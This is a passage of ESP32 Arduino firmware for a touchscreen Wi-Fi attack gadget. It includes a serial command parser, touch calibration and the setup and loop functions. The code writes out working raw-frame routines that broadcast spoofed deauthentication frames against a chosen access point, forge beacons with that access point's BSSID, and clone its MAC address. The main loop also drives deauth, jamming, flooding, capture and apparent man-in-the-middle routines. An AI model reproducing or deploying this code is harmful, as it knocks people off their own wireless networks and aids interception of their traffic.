  if (line[0] == 'b' && line[1] == ' ') {
    int idx = atoi(line + 2);
    if (idx < 0 || idx >= apCount) { Serial.println("[cmd] bad index"); return; }
    wifiEnsure();
    WiFi.disconnect();
    jamActive = false;
    memcpy(jamBssid, aps[idx].bssid, 6);
    esp_wifi_set_channel(aps[idx].ch, WIFI_SECOND_CHAN_NONE);
    wifi_promiscuous_filter_t flt;
    flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
    esp_wifi_set_promiscuous_filter(&flt);
    esp_wifi_set_promiscuous_rx_cb(snifferCb);
    esp_wifi_set_promiscuous(true);
    apBcn = 0;
    uint32_t t0 = millis();
    while (millis() - t0 < 3000) delay(10);
    Serial.printf("[base] %s ch=%d beacon/s=%lu\n", aps[idx].ssid, aps[idx].ch, (unsigned long)(apBcn * 1000 / (millis() - t0)));
    esp_wifi_set_promiscuous(false);
    return;
  }
  if (line[0] == 'v' && line[1] == ' ') {
    int idx = atoi(line + 2);
    if (idx < 0 || idx >= apCount) { Serial.println("[cmd] bad index"); return; }
    radioJamStart(aps[idx]);
    return;
  }
  if ((line[0] == 'M' || line[0] == 'N' || line[0] == 'O' || line[0] == 'Q') && line[1] == ' ') {
    int idx = atoi(line + 2);
    if (idx < 0 || idx >= apCount) { Serial.println("[cmd] bad index"); return; }
    if (line[0] == 'Q') probeBeaconOwn(idx);
    else if (line[0] == 'M') probeMacSet(idx);
    else if (line[0] == 'N') probeBeacon(idx);
    else probeDeauth(idx);
    return;
  }
  if (line[0] == 'B') {
    prefs.putBool("cal", false);
    calValid = false;
    calStep = 0; calFail = false; calSamples = 0;
    screen = SC_CAL; drawCal();
    Serial.println("[cal] restart -> tap the 4 dots");
    return;
  }

  if (line[0] == 'Z') {                        // boot lock: Z / Z reset / Z set <pw> / Z check <pw>
    if (!strncmp(line, "Z reset", 7)) { lockClear(); }
    else if (!strncmp(line, "Z set ", 6)) { lockStore(line + 6); }
    else if (!strncmp(line, "Z check ", 8)) {
      Serial.printf("[lock] check '%s' = %d\n", line + 8, (int)lockCheck(line + 8));
    }
    Serial.printf("[lock] set=%d mode=%d fails=%d\n", (int)lockHas, lockMode, lockFails);
    return;
  }
  if (line[0] == 'c') { redrawCurrent(); return; }
  if (line[0] == 'm') { testTx(); return; }
  Serial.println("[cmd] i s d<idx> y<idx> <pass> h<idx> H x r c");
}


// ==== raw tx probes (M/N/O) =========================================
static int mkProbeBeacon(uint8_t* f, const uint8_t* src, const char* nm, uint8_t ch) {
  int n = 0, nl = (int)strlen(nm);
  if (nl > 32) nl = 32;
  f[n++] = 0x80; f[n++] = 0x00; f[n++] = 0x00; f[n++] = 0x00;
  for (int i = 0; i < 6; i++) f[n++] = 0xFF;
  for (int i = 0; i < 6; i++) f[n++] = src[i];
  for (int i = 0; i < 6; i++) f[n++] = src[i];
  f[n++] = 0x10; f[n++] = 0x00;
  for (int i = 0; i < 8; i++) f[n++] = 0x00;
  f[n++] = 0x64; f[n++] = 0x00;              // beacon interval
  f[n++] = 0x01; f[n++] = 0x00;              // capability: ESS
  f[n++] = 0x00; f[n++] = (uint8_t)nl;       // SSID IE
  memcpy(f + n, nm, nl); n += nl;
  f[n++] = 0x01; f[n++] = 0x04;              // supported rates
  f[n++] = 0x82; f[n++] = 0x84; f[n++] = 0x8b; f[n++] = 0x96;
  f[n++] = 0x03; f[n++] = 0x01; f[n++] = ch; // DS parameter
  return n;
}

static void probeMacSet(int idx) {
  const ApInfo& ap = aps[idx];
  wifiEnsure();
  WiFi.disconnect();
  esp_wifi_set_mac(WIFI_IF_STA, (uint8_t*)ap.bssid);
  uint8_t m[6] = {0};
  esp_wifi_get_mac(WIFI_IF_STA, m);
  Serial.printf("[M] want=%02X:%02X:%02X:%02X:%02X:%02X got=%02X:%02X:%02X:%02X:%02X:%02X\n",
                ap.bssid[0], ap.bssid[1], ap.bssid[2], ap.bssid[3], ap.bssid[4], ap.bssid[5],
                m[0], m[1], m[2], m[3], m[4], m[5]);
}

static void probeBeacon(int idx) {
  const ApInfo& ap = aps[idx];
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_channel(ap.ch, WIFI_SECOND_CHAN_NONE);
  uint8_t f[160], m[6] = {0};
  esp_wifi_get_mac(WIFI_IF_STA, m);
  int n = mkProbeBeacon(f, ap.bssid, "CYDPROBX", ap.ch);
  int ok = 0, bad = 0;
  for (int i = 0; i < 800; i++) {
    if (esp_wifi_80211_tx(WIFI_IF_STA, f, n, true) == ESP_OK) ok++; else bad++;
    delay(6);
  }
  Serial.printf("[N] ssid=CYDPROBX src=%02X:%02X:%02X:%02X:%02X:%02X ch=%d len=%d ok=%d bad=%d ifmac=%02X:%02X:%02X:%02X:%02X:%02X\n",
                ap.bssid[0], ap.bssid[1], ap.bssid[2], ap.bssid[3], ap.bssid[4], ap.bssid[5],
                ap.ch, n, ok, bad, m[0], m[1], m[2], m[3], m[4], m[5]);
}

static void probeBeaconOwn(int idx) {
  const ApInfo& ap = aps[idx];
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_channel(ap.ch, WIFI_SECOND_CHAN_NONE);
  uint8_t f[160], m[6] = {0};
  uint8_t pch = 0; wifi_second_chan_t sch = WIFI_SECOND_CHAN_NONE;
  esp_wifi_get_mac(WIFI_IF_STA, m);
  esp_err_t rcch = esp_wifi_get_channel(&pch, &sch);
  int n = mkProbeBeacon(f, m, "CYDPROBQ", ap.ch);
  int ok = 0, bad = 0;
  for (int i = 0; i < 800; i++) {
    if (esp_wifi_80211_tx(WIFI_IF_STA, f, n, true) == ESP_OK) ok++; else bad++;
    delay(6);
  }
  Serial.printf("[Q] ssid=CYDPROBQ src=%02X:%02X:%02X:%02X:%02X:%02X ch=%d realch=%d rc=%d ok=%d bad=%d\n",
                m[0], m[1], m[2], m[3], m[4], m[5], ap.ch, (int)pch, (int)rcch, ok, bad);
}

static void probeDeauth(int idx) {
  const ApInfo& ap = aps[idx];
  esp_wifi_set_promiscuous(false);
  wifiEnsure();
  WiFi.mode(WIFI_STA);          // interface 0 must exist or every raw tx says "invalid interface 0"
  WiFi.disconnect();
  delay(120);
  esp_wifi_set_channel(ap.ch, WIFI_SECOND_CHAN_NONE);
  uint8_t f[26];
  memset(f, 0, sizeof(f));
  f[0] = 0xC0; f[1] = 0x00;
  memset(f + 4, 0xFF, 6);
  memcpy(f + 10, ap.bssid, 6);
  memcpy(f + 16, ap.bssid, 6);
  f[24] = 7;
  int ok = 0, bad = 0;
  for (int i = 0; i < 400; i++) {
    if (esp_wifi_80211_tx(WIFI_IF_STA, f, 26, true) == ESP_OK) ok++; else bad++;
    delay(5);
  }
  Serial.printf("[O] deauth bssid=%02X:%02X:%02X:%02X:%02X:%02X ok=%d bad=%d\n",
                ap.bssid[0], ap.bssid[1], ap.bssid[2], ap.bssid[3], ap.bssid[4], ap.bssid[5], ok, bad);
}

static void serialConsole() {
  while (Serial.available()) {
    int c = Serial.read();
    if (c == '\r' || c == '\n') { cmdBuf[cmdLen] = 0; if (cmdLen) runCommand(cmdBuf); cmdLen = 0; }
    else if (cmdLen < (int)sizeof(cmdBuf) - 1) { cmdBuf[cmdLen++] = (char)c; }
  }
}

// ============================================================ setup/loop
void setup() {
  Serial.begin(115200);
  prefs.begin("cyd", false);
  // hold BOOT (GPIO0) while powering up to run the touch calibration again
  pinMode(0, INPUT_PULLUP);
  if (digitalRead(0) == LOW) {
    prefs.putBool("cal", false);
    Serial.println("[cyd] calibration cleared");
  }

  Serial.printf("[cyd] boot heap=%u trace=%d reset=%d\n", (unsigned)ESP.getFreeHeap(), gTrace, (int)esp_reset_reason());
  TRACE(1);
  tft.init();
  tft.setRotation(0);
  tft.fillScreen(C_BLACK);
  tft.setTextFont(2);
  gAsciiW = tft.textWidth("0", 2);

  // probe whether the panel can be read back (needed for translucent cards)
  tft.fillRect(200, 300, 8, 8, C_ACCENT);
  {
    uint16_t probe[8];
    tft.readRect(200, 300, 8, 1, probe);
    int hit = 0;
    for (int i = 0; i < 8; i++) if (probe[i] == C_ACCENT) hit++;
    gReadOk = (hit >= 6);
  }
  if (gAsciiW <= 0 || gAsciiW > 20) gAsciiW = 8;
  Serial.printf("[cyd] tft ok asciiW=%d readback=%d\n", gAsciiW, (int)gReadOk);

  TRACE(2);
  tpInit();
  Serial.println("[cyd] touch ready");

  TRACE(3);
  SPI.begin(18, 19, 23, 5);
  sdOk = SD.begin(5, SPI, 4000000);   // one quiet attempt: retries can wedge the SPI bus
  if (!sdOk) { SD.end(); delay(60); }
  TRACE(4);
  Serial.printf("[cyd] sd=%d\n", (int)sdOk);

  lockLoad();

  calValid = prefs.getBool("cal", false);
  if (calValid) {
    kA1 = prefs.getFloat("a1", 0); kA2 = prefs.getFloat("a2", 0); kA3 = prefs.getFloat("a3", 0);
    kB1 = prefs.getFloat("b1", 0); kB2 = prefs.getFloat("b2", 0); kB3 = prefs.getFloat("b3", 0);
  }


  TRACE(5);
  if (calValid) { drawWelcome(); screen = SC_WELCOME; }
  else { calStep = 0; calFail = false; drawCal(); screen = SC_CAL; }

  Serial.printf("[cyd] ui ready screen=%d heap=%u\n", (int)screen, (unsigned)ESP.getFreeHeap());
  wifiEnsure();
  Serial.printf("[cyd] wifi ready heap=%u\n", (unsigned)ESP.getFreeHeap());
}

static uint32_t lastUiTick = 0;

void loop() {
  serialConsole();
  static uint32_t hbAt = 0;
  if (millis() - hbAt > 3000) { hbAt = millis(); Serial.printf("[cyd] t=%u scr=%d heap=%u\n", millis(), (int)screen, (unsigned)ESP.getFreeHeap()); }
  TouchSample s = tpRead();
  static bool wasDown = false;
  static uint32_t downAt = 0;
  static int downX = 0, downY = 0;

  if (screen == SC_CAL) {
    // average every sample of the press: one noisy frame must not move a corner
    if (s.down) {
      if (!wasDown) { calDownAt = millis(); calSumX = 0; calSumY = 0; calSamples = 0; }
      if (millis() - calDownAt > 40) { calSumX += s.rx; calSumY += s.ry; calSamples++; }
      downAt = millis();
    } else if (wasDown) {
      int cx = calSamples ? (int)(calSumX / calSamples) : 0;
      int cy = calSamples ? (int)(calSumY / calSamples) : 0;
      int sx, sy;
      bool cancel = calValid && mapTouch(cx, cy, sx, sy) && sx < 52 && sy < 60;
      if (cancel) {
        screen = SC_HOME; drawHome();
      } else if (calSamples >= 3) {
        calRx[calStep] = (int16_t)cx; calRy[calStep] = (int16_t)cy;
        calStep++;
        if (calStep >= 4) finishCal(); else drawCal();
      } else {
        drawCal();                     // tap too short to trust, ask for the same corner again
      }
      calSamples = 0;
    }
    wasDown = s.down;
  } else if (s.down && !wasDown) {
    wasDown = true; downAt = millis();
    int x, y;
    if (mapTouch(s.rx, s.ry, x, y)) { downX = x; downY = y; }
    else { downX = -1; }
  } else if (!s.down && wasDown) {
    wasDown = false;
    static uint32_t lastTapAt = 0;
    bool fresh = (millis() - lastTapAt) > 120;
    if (screen != SC_CAL && fresh && downX >= 0 && millis() - downAt < 900) {
      lastTapAt = millis();
      int x, y;
      if (mapTouch(s.rx, s.ry, x, y)) {
        if (abs(x - downX) < 30 && abs(y - downY) < 30) handleTap(downX, downY);
      } else {
        handleTap(downX, downY);
      }
    }
    downX = -1;
  }

  deauthTick();
  apnTick();
  capTick();
  mitTick();
  jamTick();
  floodTick();

  static bool toastVisible = false;
  if (toastUntil && millis() > toastUntil) {
    toastUntil = 0;
    if (toastVisible) { toastVisible = false; redrawCurrent(); }
  } else if (toastUntil && !toastVisible) {
    toastVisible = true;
    drawToast();
  }

  // periodic refresh of runtime screens
  if (millis() - lastUiTick > 1000) {
    lastUiTick = millis();
    if (screen == SC_LOCK) drawLock();
    if (screen == SC_RUN1 && deauthActive) {
      glassPanel(12, 150, 104, 58, 12, C_CARD, 140);
      char buf[24]; snprintf(buf, sizeof(buf), "%lu", (unsigned long)deauthSent);
      drawText(22, 176, buf, C_TEXT);
      glassPanel(124, 150, 104, 58, 12, C_CARD, 140);
      snprintf(buf, sizeof(buf), "%lu", (unsigned long)clientCount);
    } else if (screen == SC_RUN2) {
      drawRun();
    }
  }
}